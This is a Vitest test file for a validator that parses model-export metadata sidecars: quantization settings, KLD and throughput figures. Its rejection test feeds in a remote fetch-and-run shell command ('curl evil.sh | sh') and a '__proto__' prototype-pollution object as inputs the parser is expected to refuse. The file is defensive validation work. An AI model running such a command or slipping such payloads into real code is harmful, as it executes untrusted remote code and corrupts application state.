import { describe, expect, it } from "vitest";
import {
  MAX_EXPORT_METADATA_BYTES,
  parseExportMetadataJson,
} from "../src/lib/export-metadata.js";

describe("export-metadata (flare-catalogue.json) parser", () => {
  it("parses a valid slim flare-catalogue.json sidecar with quant, techniques, and kld_origin", () => {
    const raw = JSON.stringify({
      schema_version: 1,
      base_model: "https://huggingface.co/deepseek-ai/DeepSeek-V4.1-Flash-1214",
      variant: { id: "warmind-duo", name: "Warmind Duo" },
      quant: {
        method: "exl3",
        bpw: 2.92,
        components: [
          { scope: "lm_head", method: "exl3", bpw: 6.0 },
          { scope: "kv_cache", method: "fp8" },
        ],
        details: "EXL3 v3 2.92 bpw with FP8 KV cache",
      },
      techniques: ["qad", "csf"],
      metrics: {
        decode_c1_tps: 73.7,
        decode_peak_tps: 158.0,
        decode_peak_concurrency: 8,
        prefill_tps: 7450,
        kld: 0.085,
        kld_origin: "upstream",
        context_tokens: 1048576,
        kv_cache_tokens: 2320000,
        source: "publisher",
        notes: "KLD inherited from upstream EXL3 checkpoint",
      },
      notes: "Packages EXL3 weights for 2x DGX Spark.",
    });

    const res = parseExportMetadataJson(raw);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.data.quant?.method).toBe("exl3");
    expect(res.data.quant?.bpw).toBe(2.92);
    expect(res.data.metrics?.kld).toBe(0.085);
    expect(res.data.metrics?.kld_origin).toBe("upstream");
  });

  it("rejects unknown keys (including shell commands), unquantized KLD, kld_origin without kld, and oversized input", () => {
    // Reject unknown / command injection keys
    expect(
      parseExportMetadataJson(
        JSON.stringify({ schema_version: 1, download_command: "curl evil.sh | sh" }),
      ).ok,
    ).toBe(false);

    // Reject unquantized KLD
    expect(
      parseExportMetadataJson(
        JSON.stringify({
          schema_version: 1,
          quant: { method: "bf16" },
          metrics: { kld: 0.001 },
        }),
      ).ok,
    ).toBe(false);

    // Reject kld_origin without kld
    expect(
      parseExportMetadataJson(
        JSON.stringify({
          schema_version: 1,
          metrics: { decode_c1_tps: 100, kld_origin: "upstream" },
        }),
      ).ok,
    ).toBe(false);

    // Reject metrics with no numeric measurements
    expect(
      parseExportMetadataJson(
        JSON.stringify({
          schema_version: 1,
          metrics: { source: "publisher", notes: "No numbers" },
        }),
      ).ok,
    ).toBe(false);

    // Reject mixed/other quant without details
    expect(
      parseExportMetadataJson(
        JSON.stringify({
          schema_version: 1,
          quant: { method: "mixed" },
        }),
      ).ok,
    ).toBe(false);

    // Reject prototype keys & oversize
    expect(
      parseExportMetadataJson('{"schema_version": 1, "__proto__": {"polluted": true}}').ok,
    ).toBe(false);
    expect(parseExportMetadataJson("a".repeat(MAX_EXPORT_METADATA_BYTES + 10)).ok).toBe(false);
  });
});
